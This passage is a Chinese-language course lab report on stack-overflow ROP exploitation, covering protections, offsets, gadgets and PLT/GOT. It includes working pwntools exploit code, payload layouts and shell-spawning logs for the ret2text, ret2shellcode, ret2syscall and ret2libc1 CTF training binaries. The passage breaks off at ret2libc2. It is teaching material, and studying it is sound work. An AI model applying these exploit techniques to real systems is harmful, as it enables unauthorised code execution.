# 1 实验目标与安全背景

## 1.1 实验目标

本实验围绕 Linux x86 用户态栈溢出，复现并分析六种基本 ROP 利用：ret2text、ret2shellcode、ret2syscall、ret2libc1、ret2libc2、ret2libc3；在此基础上完成 CTF-wiki 的中级 ret2csu 与高级 ret2dlresolve。目标不是背下几段 exploit，而是建立一条可复用的分析路径：先确认二进制保护与漏洞位置，再找出可用的代码原语与内存原语，最后把原语组织成可验证的利用链。

具体目标如下：

- 理解 ELF 装入、虚拟内存布局、栈帧与 cdecl 调用约定，能够从反汇编和动态调试中确定“缓冲区到返回地址”的偏移。
- 理解 NX、ASLR、PIE、RELRO、Canary 的作用与边界，能够解释每种 ROP 手法分别在绕过什么保护。
- 掌握 `checksec`、`objdump`、`readelf`、ROPgadget、pwntools、gdb 的基本用法，并能把调试结果写成可复查的证据。
- 对每个题目给出：保护分析、漏洞定位、利用原理、payload 布局、exploit 代码、实际运行结果与失败复盘。
- 在 32 位与 64 位、基本与中高级手法之间建立对照，说明“为什么这道题只能用这种手法”。

## 1.2 从冯·诺伊曼结构到 ROP

冯·诺伊曼结构把指令和数据放在同一地址空间中，CPU 只根据当前指令指针解释内存内容。这个设计带来了通用性，也带来了一个难以消除的弱点：攻击者只要能让程序把数据当作指令执行，就能改变程序语义。栈溢出正是最直接的一种途径：`gets`、`strcpy`、`read` 等函数不检查目标缓冲区边界，攻击者写入的字节会覆盖栈上的返回地址，函数返回时 `ret` 从被覆盖的地址取指。

最古老的利用方式是向栈上写入 shellcode，再跳到栈上执行。NX（No-eXecute，Windows 上称 DEP）把数据页标记为不可执行，直接执行栈上代码会触发段错误。ROP（Return-Oriented Programming）换了一个思路：既然数据段不能执行，就去代码段里寻找以 `ret` 结尾的短指令序列（gadget），用栈上的返回地址把它们串起来，拼出等价于攻击逻辑的指令流。每个 gadget 执行完 `ret`，控制流就交给栈上的下一个地址，于是攻击者用“数据”驱动了“代码”。

一个 ROP 利用通常需要两个条件：

1. 存在可以控制返回地址的漏洞（栈溢出、格式化字符串写、堆上的函数指针等）。
2. 能找到满足需求的 gadget，或者能找到可调用的函数/系统调用入口。

本实验的六个基础题目分别展示了“代码段已有 system”“代码段没有 system 但可写可执行”“没有 system 但有系统调用”“有 libc 但缺 `/bin/sh`”“libc 地址未知”等不同要素组合；中级 ret2csu 展示 64 位下通用 gadget 的组织；高级 ret2dlresolve 则直接欺骗动态链接器。

## 1.3 二进制保护机制

`checksec` 把常见保护归纳为几项。理解它们的关键不是背缩写，而是知道每项保护改变了哪个地址空间属性。

| 保护 | 作用 | 对本实验的影响 |
| --- | --- | --- |
| NX / DEP | 数据页不可执行 | ret2shellcode 需要可执行的 `buf2`；其余题目用 ROP 绕过 |
| Stack Canary | 返回地址前插入 cookie，函数返回前校验 | 本题靶场均未开启；若开启需要先泄露/绕过 |
| ASLR | 随机化栈、堆、mmap、libc 的基址 | ret2libc3、ret2csu 需要泄露 libc 地址；页内偏移不变 |
| PIE | 随机化可执行文件基址 | 本题基本靶场均 No PIE，代码地址固定；PIE 下需先泄露基址 |
| RELRO | 重定位表/GOT 的写权限 | Partial RELRO 允许改写 GOT；ret2dlresolve 依赖这一点 |
| 其他 | CET/IBT、SHSTK 等 | 本实验靶场为老二进制，未实际启用；报告中只作讨论 |

课件第 8 至 12 页给出了这几种保护的直观解释。本实验的靶场保护组合如下表，全部由 `pwn checksec` 实测得到，原始输出保存在 `evidence/checksec/all.txt`。

| 题目 | 架构 | NX | PIE | RELRO | Canary | 关键保护含义 |
| --- | --- | --- | --- | --- | --- | --- |
| ret2text | i386 | 开 | 关 | Partial | 无 | 代码段可直接复用 |
| ret2shellcode | i386 | 关/栈可执行 | 关 | Partial | 无 | 需要 RWX 数据段 |
| ret2syscall | i386 | 开 | 关 | Partial | 无 | 静态链接，自带 gadget |
| ret2libc1 | i386 | 开 | 关 | Partial | 无 | 有 system@plt 与 `/bin/sh` |
| ret2libc2 | i386 | 开 | 关 | Partial | 无 | 缺 `/bin/sh`，但有 gets |
| ret2libc3 | i386 | 开 | 关 | Partial | 无 | 缺 system 与 `/bin/sh`，需泄露 |
| ret2csu | amd64 | 开 | 关 | Partial | 无 | 64 位参数寄存器多，用 csu gadget |
| ret2dlresolve | i386 | 开 | 关 | Partial | 无 | 可伪造重定位项 |

## 1.4 本实验覆盖的案例

课件要求“复现课堂上讲授的 4~5 种 ROP 利用”，并从中高级 ROP 中任选一题写 4 页以上报告。本实验按更高标准完成：

- 六种基本 ROP 全部复现，而不是只做 4~5 种。
- 中级 ret2csu 与高级 ret2dlresolve 都完成，而不是二选一；两节合计超过 10 页。
- 覆盖 32 位与 64 位、静态链接与动态链接、No PIE 与 ASLR 泄露、Partial RELRO 与无 RELRO 的差异。
- 所有利用都由 `tools/run_all.py` 自动重跑，保存 `evidence/verify.json` 与逐题日志。
- 报告保留失败尝试与环境差异（尤其是 ret2shellcode 的 RW/RWX 差异），不把“一次成功”当作完整结论。

| 编号 | 案例 | 对应课件页码 | 本报告章节 |
| --- | --- | --- | --- |
| 1 | ret2text | 17–25 | 第 4 节 |
| 2 | ret2shellcode | 26–30 | 第 5 节 |
| 3 | ret2syscall | 31–38 | 第 6 节 |
| 4 | ret2libc1 | 39–48 | 第 7 节 |
| 5 | ret2libc2 | 49–58 | 第 8 节 |
| 6 | ret2libc3 | 59–71 | 第 9 节 |
| 7 | 中级 ret2csu | CTF-wiki medium-rop | 第 10 节 |
| 8 | 高级 ret2dlresolve | CTF-wiki advanced-rop | 第 11 节 |

## 1.5 报告与证据的组织

本报告中的所有运行结果都来自同一套可复现环境：macOS arm64 上的 Docker Desktop，运行 `linux/amd64` 的 Ubuntu 20.04 容器，容器内 glibc 2.31、gcc 9.4、pwntools 4.15.1。源码、靶场、Dockerfile、证据和报告源文件都在同一个 Git 仓库中；报告中的地址是某一次具体运行的结果，ASLR 会使运行时地址变化，但偏移、gadget 地址（No PIE）和结构布局是稳定的。

证据目录如下：

| 路径 | 内容 |
| --- | --- |
| `evidence/checksec/` | 每个靶场的保护矩阵 |
| `evidence/disasm/` | ELF 头/段/节/动态信息、反汇编、gadget 搜索 |
| `evidence/gdb/` | qemu gdbstub 下的寄存器与栈记录 |
| `evidence/runs/` | 8 个 exploit 的 AUTO 模式完整日志 |
| `evidence/verify.json` | 自动化验证汇总（环境、逐题 returncode、标记） |
| `evidence/hashes.txt` | 靶场、补丁版、exploit 的 SHA-256 |

# 2 实验环境与可复现性

## 2.1 环境选择

课件第 45 页在分析 `system` 的栈帧时使用了 `libc6-i386.so v2.31`，因此本实验选择 Ubuntu 20.04（glibc 2.31）作为靶场环境。这样既能与课堂分析对齐，也能让 ret2libc3 的 `__libc_start_main`、`system`、`/bin/sh` 偏移有明确出处。

| 项目 | 版本/说明 |
| --- | --- |
| 宿主机 | macOS 27.2.1，Apple Silicon（arm64） |
| 容器运行时 | Docker Desktop 29.6.1，`--platform linux/amd64` |
| 靶场系统 | Ubuntu 20.04.6 LTS，内核 6.12.76-linuxkit |
| glibc | i386: 2.31-0ubuntu9.17；x86-64: 2.31 |
| 编译器/链接器 | gcc 9.4.0，GNU ld 2.34 |
| 调试器 | gdb 9.2；qemu-user 4.2.1（gdbstub） |
| 利用框架 | pwntools 4.15.1，ROPgadget 7.7 |
| Python | 3.8.10（容器内） |

## 2.2 一键环境

仓库中的 `docker/Dockerfile` 固定了上述版本，`docker/run.sh` 负责检查 Docker、构建镜像并挂载源码目录：

```bash
cd 宋禹彤_202628015059017_ex2A_src
./docker/run.sh                 # 进入容器 shell
./docker/run.sh bash -lc 'pwn checksec targets/ret2text'
```

首次构建约 3–6 分钟（主要耗时在 apt 和 pip）。镜像名默认为 `lab2a:latest`，可用 `LAB2A_IMAGE` 覆盖。容器内工作目录是 `/lab`，也就是源码根目录。

`Dockerfile` 的关键内容：

```dockerfile
FROM ubuntu:20.04
RUN dpkg --add-architecture i386 && apt-get update && apt-get install -y \
    binutils file gcc-multilib gdb git less libc6:i386 libc6-dbg:i386 \
    make netcat-openbsd patchelf python3 python3-pip qemu-user vim-tiny
RUN python3 -m pip install --no-cache-dir pwntools==4.15.1 ROPgadget==7.7
```

## 2.3 靶场来源与哈希

靶场来自 CTF-wiki 的 [ctf-challenges](https://github.com/ctf-wiki/ctf-challenges) 仓库，具体路径写在 `targets/README.md`。为便于复查，`targets/fetch_targets.sh` 可以重新下载，`targets/SHA256SUMS` 记录原始文件哈希。原始文件如下（节选，完整清单见 `evidence/hashes.txt`）：

| 文件 | SHA-256（前 16 位） | 说明 |
| --- | --- | --- |
| `ret2text` | `edf54bc12bb24c98` | 课堂 ret2text 例题 |
| `ret2shellcode` | `ef0b9645c0c5609d` | 原始数据段为 RW |
| `ret2syscall` | `d0886c2165237b99` | 静态链接 |
| `ret2libc1` | `c5603c89e49279a6` | Partial RELRO |
| `ret2libc2` | `dbad0d8698945060` | 无 `/bin/sh` |
| `ret2libc3` | `f3683777aae2eb28` | 无 `system`/`/bin/sh` |
| `level5` | `16c4c3a872b2cf50` | 中级 ret2csu，x86-64 |
| `main.c` | `7c5ae6c7f8764e76` | ret2dlresolve 源码 |

## 2.4 ret2shellcode 的数据段差异

这是本实验最重要的环境差异，必须单独说明。

`ret2shellcode` 的源码把 `gets` 读到的内容复制到 `.bss` 的 `buf2`（`0x0804a080`），然后返回。课堂幻灯片和 CTF-wiki 教程默认 `buf2` 所在页可执行，因此 payload 是“shellcode + 填充 + `p32(buf2)`”。但当前 ctf-challenges 仓库中的二进制，其第二个 `PT_LOAD` 只有 `RW` 权限：

```text
LOAD off 0x00000f08 vaddr 0x08049f08 ... flags rw-
```

在 Ubuntu 20.04 上直接按课件 payload 运行，返回 `buf2` 时会因取指失败而 `SIGSEGV`。这不是 exploit 写错，而是靶场二进制与课件环境的差异。为了在不改变代码、数据、符号和地址的前提下复现课堂场景，本实验增加 `tools/patch_rwx.py`：

```bash
python3 tools/patch_rwx.py targets/ret2shellcode targets/ret2shellcode_rwx \
    --contains 0x804a080
```

脚本只解析 ELF program header，把覆盖 `0x804a080` 的 `PT_LOAD` 的 `p_flags` 从 `0x6`（RW）改为 `0x7`（RWE），然后重新计算哈希。补丁前后：

| 文件 | PT_LOAD flags | SHA-256（前 16 位） |
| --- | --- | --- |
| `ret2shellcode` | `RW` | `ef0b9645c0c5609d` |
| `ret2shellcode_rwx` | `RWE` | `2815c4e76c071578` |

报告第 5 节保留“原版失败 → 补丁 → 成功”的对照，而不是只展示成功结果。这样做的好处是：读者能明确知道哪些结论依赖靶场的可执行段，哪些结论依赖 exploit 本身。

## 2.5 ret2dlresolve 靶场的编译

`main.c` 来自 2015-XDCTF-pwn200。`targets/Makefile` 用固定参数编译：

```bash
gcc -fno-stack-protector -fcf-protection=none -m32 -z relro -z lazy -no-pie \
    main.c -o main_partial_relro_32
```

`-fcf-protection=none` 是为了关闭 Ubuntu 20.04 gcc 默认的 CET 标记，得到与 CTF-wiki 教程一致的经典 i386 PLT 布局。即使读者重新编译导致地址变化，`advanced/ret2dlresolve/exploit.py` 也会从 ELF 动态计算 `.plt`、`.rel.plt`、`.dynsym`、`.dynstr`、`.gnu.version` 的地址，并在 bss 范围内搜索满足版本表条件的 `base`，不写死 `0x080487c2`。

编译后的关键节地址：

| 节 | 地址 | 用途 |
| --- | --- | --- |
| `.dynsym` | `0x0804820c` | 动态符号表 |
| `.dynstr` | `0x080482ac` | 动态字符串表 |
| `.gnu.version` | `0x08048318` | 符号版本表 |
| `.rel.plt` | `0x08048364` | PLT 重定位表 |
| `.plt` | `0x08049030` | PLT0 与各函数桩 |
| `.bss` | `0x0804c028` | 可写的伪造区 |
| `write@got` | `0x0804c01c` | 伪造重定位的 `r_offset` |

## 2.6 Apple Silicon 上的调试绕行

本实验的容器运行在 Apple Silicon 上。Docker Desktop 的 `linux/amd64` 用户态模拟不支持 ptrace，直接在容器内运行 `gdb ./ret2text` 会得到：

```text
warning: Error disabling address space randomization: Operation not permitted
Couldn't get registers: Input/output error.
```

这不是 gdb 安装错误，而是模拟层的能力限制。为了仍然能给出寄存器级的证据，本实验使用 qemu-user 自带的 gdbstub：`qemu-i386 -g 1234 ./target` 启动后监听 TCP，gdb 用 `target remote` 连接，不经过 ptrace。`tools/gdb_qemu.sh` 封装了这个流程：

```bash
tools/gdb_qemu.sh targets/ret2text 0x80486ae
tools/gdb_qemu.sh targets/level5 0x40057f
```

实测输出（节选）：

```text
Breakpoint 1, 0x080486ae in main () at ret2text.c:24
ebp            0xffffed68          0xffffed68
eax            0xffffecfc          -4868
esp            0xffffece0          0xffffece0
```

`ebp - eax = 0x6c`，也就是缓冲区到 saved ebp 的距离；再加 4 字节 saved ebp，返回地址偏移为 `0x70 = 112`。这与后面所有基本题目的 payload 偏移一致。报告中的 gdb 记录都来自这个链路，没有伪造截图。

![图 1　实验环境与调试链路：macOS → Docker → qemu gdbstub → gdb](figures/fig08_environment.png)

## 2.7 复现与验证命令

在容器内、源码根目录执行：

```bash
# 1. 编译 ret2dlresolve 靶场（首次）
make -C targets main_partial_relro_32

# 2. 采集保护矩阵、反汇编、gadget、gdb、运行日志、哈希
./tools/collect_evidence.sh

# 3. 只重跑全部 exploit
python3 tools/run_all.py
```

`collect_evidence.sh` 会调用 `run_all.py`，最终生成 `evidence/verify.json`。其中 `all_passed` 为 `true` 表示八个案例全部通过。每题的完整输出在 `evidence/runs/<name>.log`，报告第 4–11 节引用了其中的关键片段。

## 2.8 Git 仓库

本实验的源码仓库计划发布为：

```text
https://github.com/sweetyoungthing/ucas-software-security-ex2a
```

当前仓库在本地保留了按题目拆分的提交历史，报告生成时的源码提交为 `{{SOURCE_COMMIT}}`。由于课程要求提交前代码开源，建议在最终提交前执行：

```bash
git remote add origin https://github.com/sweetyoungthing/ucas-software-security-ex2a.git
git push -u origin main
```

然后在 GitHub 仓库设置中把可见性改为 public，确认报告中的链接可以匿名访问。若暂时不发布，报告中的链接应标注“待发布”，不要把私有仓库地址当作可访问链接。

# 3 ROP 基础

## 3.1 cdecl 栈帧

32 位 Linux 用户态默认使用 cdecl 调用约定：调用者从右到左把参数压栈，`call` 指令把下一条指令的地址（返回地址）压栈，然后跳转到被调函数。被调函数的标准序言是：

```asm
push ebp
mov  ebp, esp
sub  esp, N
```

尾声是：

```asm
mov esp, ebp
pop ebp
ret
```

`ebp` 保存调用者的帧指针，函数内的局部变量通常用 `[ebp-0x..]` 寻址。`ret` 从 `[esp]` 弹出返回地址并跳转。因此，只要溢出能覆盖 `[ebp+4]`，函数返回时就会跳到攻击者指定的地址。

![图 2　cdecl 栈帧与溢出后的 payload 布局](figures/fig01_stack_payload.png)

图 2 左侧是正常栈帧：低地址在上方，依次是局部变量/buffer、saved ebp、返回地址、参数。右侧是溢出后的 payload：前 100 字节填满 buffer，12 字节填充到 saved ebp，4 字节覆盖 saved ebp，最后 4 字节覆盖返回地址。偏移 112 的来源是 `100 + 12 = 112`；不同题目的 buffer 大小和编译器对齐可能不同，必须逐题用反汇编或 gdb 确认。

## 3.2 偏移的确定

以 ret2text 为例，`main` 的反汇编在调用 `gets` 前有：

```asm
80486a7: lea eax,[esp+0x1c]
80486ab: mov DWORD PTR [esp],eax
80486ae: call 8048460 <gets@plt>
```

在 `0x80486ae` 下断点，gdb 显示 `ebp = 0xffffed68`、`eax = 0xffffecfc`，所以 `ebp - buffer = 0x6c`，返回地址在 `ebp + 4`，偏移为 `0x70 = 112`。这一步不能靠猜：`-O0/-O2`、`-fstack-protector`、编译器版本都会改变栈布局。

`tools/gdb_qemu.sh` 的固定输出包含 `info registers` 与 `x/8wx $esp`，足以完成这类计算。对于 64 位 level5，`vulnerable_function` 的 `buf` 在 `rbp-0x80`，返回地址在 `rbp+8`，偏移为 `0x88 = 136`。

## 3.3 gadget 与 ROP 链

gadget 通常是以 `ret` 结尾的短指令序列。以 ret2syscall 为例，需要控制 `eax/ebx/ecx/edx`：

```text
0x080bb196 : pop eax ; ret
0x0806eb90 : pop edx ; pop ecx ; pop ebx ; ret
0x08049421 : int 0x80
0x080be408 : "/bin/sh"
```

把这些地址按“gadget 地址 → 该 gadget 要弹出的值 → 下一个 gadget 地址”的顺序写在栈上，`ret` 就会像函数调用一样一段段执行。每个 gadget 的参数个数必须严格匹配，否则栈会错位。

ROPgadget 的搜索命令：

```bash
ROPgadget --binary targets/ret2syscall --only 'pop|ret' | grep -E 'pop eax ; ret$|pop edx ; pop ecx ; pop ebx ; ret$'
ROPgadget --binary targets/ret2syscall --only 'int' | grep 'int 0x80'
ROPgadget --binary targets/ret2syscall --string '/bin/sh'
```

## 3.4 PLT/GOT 与延迟绑定

动态链接的程序调用 libc 函数时，通常先跳到 PLT 桩，再由 PLT 桩跳到 GOT 中保存的地址。第一次调用时 GOT 还没有解析，PLT 桩会把重定位索引压栈，跳到 PLT0；PLT0 把 `link_map` 压栈并跳到 `_dl_runtime_resolve`。解析器查符号表、找到 libc 中的函数地址，写回 GOT，然后跳过去执行。之后的调用直接走 GOT。

![图 3　PLT/GOT 延迟绑定：第一次调用与解析后](figures/fig10_plt_got.png)

这个机制是 ret2libc1/2/3 和 ret2dlresolve 的分水岭：

- ret2libc1 直接调用 `system@plt`，不关心 GOT 里是什么，只要 PLT 桩能解析 `system`。
- ret2libc3 用 `puts` 输出 `__libc_start_main@got` 的内容，得到 libc 中某个函数的真实地址，再反推 libc 基址。
- ret2dlresolve 不泄露 libc，而是伪造一个重定位项，让解析器把“system”解析出来并写回 GOT。

## 3.5 从保护到手法

下表把保护与手法对应起来。注意“绕过”不等于“关闭”：ROP 并没有让 NX 失效，它只是不再执行数据；ret2libc3 也没有关闭 ASLR，它只是先泄露一个地址。

| 保护 | 直接后果 | 本实验的应对 |
| --- | --- | --- |
| NX | 栈/堆 shellcode 不可执行 | ret2text/ret2libc/ret2syscall；ret2shellcode 依赖 RWX 数据段 |
| ASLR | libc、栈、mmap 基址随机 | ret2libc3、ret2csu 泄露 libc 地址；No PIE 题不用管代码基址 |
| PIE | 代码基址随机 | 本题 No PIE；若开启需先泄露代码地址 |
| Partial RELRO | GOT 可写 | ret2libc3 的泄露、ret2dlresolve 的伪造重定位 |
| Canary | 返回地址前有 cookie | 本题未开启；若开启需先泄露 cookie 或绕开返回地址 |

# 4 ret2text

## 4.1 题目与保护

ret2text 的目标是复用程序自身的代码。靶场 `ret2text` 是 32 位、No PIE、仅开启 NX 的 bamboofox 例题。`main` 里有一个 `gets(buf)`，`secure()` 里有一段 `system("/bin/sh")` 的代码，但正常执行路径需要先猜中 `rand()` 生成的 `secretcode`，实际上不可行。

`checksec` 结果：`Arch: i386-32-little`、`RELRO: Partial RELRO`、`Stack: No canary found`、`NX: NX enabled`、`PIE: No PIE (0x8048000)`。

## 4.2 漏洞定位

`main` 中 `gets` 的调用：

```asm
80486a7: lea eax,[esp+0x1c]
80486ab: mov DWORD PTR [esp],eax
80486ae: call 8048460 <gets@plt>
```

`gets` 不限制长度，`buf` 到返回地址的偏移是 112（第 3.2 节）。`secure()` 中可直接利用的片段：

```asm
804863a: mov DWORD PTR [esp],0x8048763   ; "/bin/sh"
8048641: call 8048490 <system@plt>
8048646: leave
8048647: ret
```

`0x0804863a` 位于 `secure()+0x3d`，跳过了前面的 `scanf` 和 `cmp`，直接把 `/bin/sh` 放到 `system` 的参数位置。由于 No PIE，这个地址在每次运行时固定。

## 4.3 payload 与利用

payload 只有三段：112 字节填充、4 字节目标地址；`main` 的 `leave; ret` 会把栈恢复到调用者帧，然后 `ret` 到 `0x0804863a`。

![图 4　ret2text：把返回地址改成 secure() 内的 system("/bin/sh") 指令](figures/fig02_ret2text.png)

核心代码（`basic/ret2text/exploit.py`）：

```python
OFFSET = 112
TARGET_INS = 0x804863A

payload = flat([b"A" * OFFSET, p32(TARGET_INS)])
p = process(TARGET)
p.recvuntil(b"do you know anything?\n")
p.sendline(payload)
p.interactive()
```

## 4.4 运行结果

`AUTO=1` 运行日志（`evidence/runs/ret2text.log` 节选）：

```text
[*] secure() = 0x80485fd, system@plt = 0x8048490
[*] 覆盖偏移 = 112 (0x70)
[*] 返回地址 -> 0x804863a
...
Maybe I will tell you next time !uid=0(root) gid=0(root) groups=0(root)
PWNED_ret2text
qemu: uncaught target signal 11 (Segmentation fault) - core dumped
```

拿到 shell 后执行 `id`，说明 `system("/bin/sh")` 生效。最后的 `SIGSEGV` 是 shell 退出后 `system` 返回到被覆盖的栈上垃圾地址造成的，不影响利用结果；如果希望干净退出，可以把 `system` 的返回地址改成 `exit@plt`，但本题的目标是拿到 shell，保留这个现象反而能说明“控制流确实被改写了”。

## 4.5 讨论

ret2text 是最简单的 ROP 形态：不需要找 gadget，不需要泄露 libc，只需要一个固定的代码地址。它的前提是“程序自身已经有一段能完成目标的代码”，这在真实程序中不常见，但作为理解 `ret` 劫持的起点非常合适。课件第 19 页特别提到现代 CPU 的访存对齐：payload 的 4 字节对齐和 `p32` 打包必须严格，否则地址会错位；本实验用 `flat` 和 `p32` 保证这一点。

# 5 ret2shellcode

## 5.1 题目与保护

ret2shellcode 的目标是执行自己写入的 shellcode。靶场 `ret2shellcode` 是 32 位、No PIE，`main` 中 `gets(buf)` 后执行 `strncpy(buf2, buf, 100)`，把输入复制到 `.bss` 的 `buf2`（`0x0804a080`）。程序本身没有 `system`，但 `buf2` 所在页在课堂环境中是可读、可写、可执行的。

`checksec` 显示 `NX disabled`、`Stack: Executable`、`RWX: Has RWX segments`。这里的 `RWX` 需要结合 program header 看：原始二进制的数据段是 RW，GNU_STACK 是 RWE；真正决定 `buf2` 能否执行的是覆盖 `0x0804a080` 的 `PT_LOAD` 的 `p_flags`。

## 5.2 数据段权限：从 RW 到 RWE

第 2.4 节已经说明：当前 ctf-challenges 仓库的二进制，其数据段 `PT_LOAD` 是 `rw-`。原版运行时的内存映射（容器内 `/proc/<pid>/maps`）：

```text
08048000-08049000 r--p  ... /lab/targets/ret2shellcode
08049000-0804a000 r--p  ... /lab/targets/ret2shellcode
0804a000-0804b000 rw-p  ... /lab/targets/ret2shellcode
```

`0x0804a080` 落在 `rw-p` 页，返回过去取指会失败。课堂幻灯片第 27 页的 `checksec` 显示 `RWX: Has RWX segments`，说明课堂使用的二进制在该段上带 `PF_X`。为了复现课堂场景，本实验用 `tools/patch_rwx.py` 只改 `p_flags`：

```text
[*] PT_LOAD[3]: vaddr=0x8049f08 filesz=0x128 memsz=0x1dc flags=0x6 (RW-)
[*] p_flags: 0x6 -> 0x7 (RWE)
[*] 输入 SHA-256: ef0b9645c0c5609d88865f831bf2deeb3ab96348ef48fe369f14c8725b17152d
[*] 输出 SHA-256: 2815c4e76c071578e1b1bcabca7e5085895addfcc8beb00c20a0eed247359560
```

补丁不改变代码、数据、符号和任何地址；`buf2` 仍然是 `0x0804a080`。报告保留原版失败记录：直接对 `ret2shellcode` 发送同样的 payload，返回 `buf2` 时会 `SIGSEGV`；对 `ret2shellcode_rwx` 发送则成功。

## 5.3 payload 与利用

payload 是 shellcode + 填充到 112 字节 + `p32(buf2)`。`gets` 读入后，`strncpy(buf2, buf, 100)` 只复制前 100 字节，因此 shellcode 必须放在前 100 字节内；本实验用 `shellcraft.sh()` 生成 44 字节 shellcode，远小于 100。

![图 5　ret2shellcode：shellcode 写入 buf2，返回地址指向 buf2](figures/fig03_ret2shellcode.png)

核心代码：

```python
OFFSET = 112
BUF2 = 0x804A080
shellcode = asm(shellcraft.sh())
payload = flat([shellcode.ljust(OFFSET, b"A"), p32(BUF2)])
```

`basic/ret2shellcode/exploit.py` 在执行前会检查目标 ELF 中覆盖 `buf2` 的 `PT_LOAD` 是否带 `PF_X`；如果读者误用原版二进制，脚本会明确报错并给出 `patch_rwx.py` 命令，而不是让程序莫名其妙地崩溃。

## 5.4 运行结果

```text
[*] buf2 所在 PT_LOAD p_flags=0x7（含 PF_X，RWX 已就绪）
[*] shellcode 长度 = 44
[*] buf2 = 0x804a080, 覆盖偏移 = 112
...
bye bye ~uid=0(root) gid=0(root) groups=0(root)
PWNED_ret2shellcode
```

## 5.5 讨论

ret2shellcode 的“完美巧合”在现实中很少见：程序既要有一个可写可执行的区域，又要有一个能把攻击者数据写到该区域的函数（这里是 `strncpy`）。现代内核和编译器通常不会同时给出 RWX 数据段；即使给了，也不一定有 `buf2` 这样的固定地址。因此它的教学价值在于理解“代码注入”与“代码复用”的分界，而不是作为通用攻击手法。

另外要注意，shellcode 的内容与架构强相关。本实验用 pwntools 的 `shellcraft.sh()` 生成 i386 的 `execve("/bin/sh", 0, 0)`，长度 44 字节；如果手写，需要确保没有 `\x00` 截断（`gets`/`strncpy` 都会在 NUL 处停止）。报告不把“shellcode 长度”当作固定值，换一个 libc/架构都可能变化。

# 6 ret2syscall

## 6.1 题目与保护

ret2syscall 的目标是在没有 `system`、也没有可执行数据段的情况下，直接发起 `execve("/bin/sh", NULL, NULL)` 系统调用。靶场 `ret2syscall` 是 32 位静态链接的 bamboofox `rop`，仅开启 NX，No PIE。静态链接意味着二进制里带有大量 libc/启动代码，gadget 非常丰富。

`checksec`：`NX enabled`、`No PIE`、`Static`（`file` 显示 statically linked）。

## 6.2 系统调用约定

i386 Linux 的系统调用通过 `int 0x80` 进入内核，调用号放在 `eax`，参数依次放在 `ebx`、`ecx`、`edx`、`esi`、`edi`、`ebp`。`execve` 的调用号是 `0xb`，参数是：

- `ebx = address("/bin/sh")`
- `ecx = 0`（argv）
- `edx = 0`（envp）

因此需要三个原语：设置 `eax=0xb`、设置 `ebx/ecx/edx`、执行 `int 0x80`。

## 6.3 gadget 搜索

```text
0x080bb196 : pop eax ; ret
0x0806eb90 : pop edx ; pop ecx ; pop ebx ; ret
0x08049421 : int 0x80
0x080be408 : "/bin/sh"
```

`pop edx; pop ecx; pop ebx; ret` 一次弹出三个值，正好对应 `edx/ecx/ebx` 的顺序；这是选择 gadget 时要注意的细节：栈上的值顺序必须与弹出顺序一致，不能按参数名的自然顺序写。

`/bin/sh` 字符串来自源码里的全局变量 `char *shell = "/bin/sh";`，静态链接后落在数据段，地址固定。`int 0x80` 在静态 libc 的代码段中，地址固定。

## 6.4 payload

![图 6　ret2syscall：用 gadget 设置寄存器后执行 int 0x80](figures/fig04_ret2syscall.png)

payload：

```text
[A × 112]
[pop eax; ret] [0xb]
[pop edx; pop ecx; pop ebx; ret] [0] [0] [addr("/bin/sh")]
[int 0x80]
```

对应代码：

```python
payload = flat([
    b"A" * 112,
    p32(0x080BB196), p32(0xB),
    p32(0x0806EB90), p32(0), p32(0), p32(0x080BE408),
    p32(0x08049421),
])
```

## 6.5 运行结果

```text
[*] /bin/sh = 0x80be408
[*] pop eax; ret = 0x80bb196
[*] pop edx; pop ecx; pop ebx; ret = 0x806eb90
[*] int 0x80 = 0x8049421
...
uid=0(root) gid=0(root) groups=0(root)
PWNED_ret2syscall
```

进程退出码为 0，说明 `execve` 成功替换了进程映像，没有出现额外的段错误。这与 ret2text/ret2libc 的 `system` 路径不同：`execve` 不 fork 子进程，直接替换当前进程，因此 shell 退出后进程也就结束。

## 6.6 讨论

ret2syscall 的关键不是“找 int 0x80”本身，而是找到一组能协同工作的 gadget。静态链接二进制里 gadget 很多，但要注意：

- `pop` 的顺序必须与栈上的值顺序一致。
- gadget 地址可能包含 `\x00`，`gets` 会截断；本题的地址 `0x080bb196` 等不含 NUL，payload 可以正常写入。
- 若二进制是 PIE，gadget 地址会随机化，需要先泄露代码基址；本题 No PIE，所以可以直接写死。
- 若没有 `/bin/sh` 字符串，可以把它写到 bss，再用 `read` 链；这就是 ret2libc2 的思路。

# 7 ret2libc1

## 7.1 题目与保护

ret2libc1 的目标是调用 libc 中的 `system`，但参数不是 `/bin/sh`。靶场 `ret2libc1` 是 32 位、No PIE、仅开启 NX 的 bamboofox 例题。`main` 中有 `gets(buf)`，`secure()` 中有 `system("shell!?")`，参数不对；但 `.rodata` 中存在 `/bin/sh` 字符串（`0x08048720`），`system@plt` 也存在（`0x08048460`）。

`checksec`：`NX enabled`、`No PIE`、`Partial RELRO`、`No canary`。

## 7.2 system 的栈帧

`system` 是普通 C 函数，按 cdecl 约定从 `[esp+4]` 取第一个参数，从 `[esp]` 取返回地址。它并不知道自己是被 `call system` 调进来的，还是被 `ret` 劫持进来的；只要栈布局符合 cdecl，它就会正常工作。因此 payload 需要：

```text
[A × 112] [system@plt] [假返回地址] [参数 = "/bin/sh"]
```

执行过程：`main` 的 `ret` 弹出 `system@plt`，`esp` 指向假返回地址；`system` 进入后按 cdecl 把假返回地址当作返回地址、把 `/bin/sh` 当作第一个参数，调用 `execve`/`/bin/sh`。假返回地址可以是任意 4 字节（本实验用 `0xdeadbeef`），因为 shell 退出后程序已经不需要正常返回。

## 7.3 payload 与运行

![图 7　ret2libc1/2/3 的 payload 对照](figures/fig05_ret2libc.png)

```python
payload = flat([
    b"A" * 112,
    p32(0x8048460),   # system@plt
    p32(0xDEADBEEF),  # 假返回地址
    p32(0x8048720),   # "/bin/sh"
])
```

运行结果：

```text
[*] system@plt = 0x8048460, /bin/sh = 0x8048720
...
uid=0(root) gid=0(root) groups=0(root)
PWNED_ret2libc1
```

## 7.4 讨论

ret2libc1 的“要素齐全”是理想情况：有 `system@plt`，有 `/bin/sh`，只需要安排返回地址。它的难点是理解 `system` 的栈帧，而不是找 gadget。课件第 44 页强调：IA-32 通过栈传参，`system` 的参数是 `[esp]+4` 的内容；这一点在 ret2libc2/3 中会反复用到。

# 8 ret2libc2

## 8.1 题目与保护

ret2libc2 把二进制中的 `/bin/sh` 字符串删掉了，但仍保留 `gets@plt` 和 `system@plt`。目标是先用 `gets` 把 `/bin/sh` 写到可写的 bss（`buf2 = 0x0804a080`），再用 `system(buf2)` 执行。

`checksec`：`NX enabled`、`No PIE`、`Partial RELRO`、`No canary`。

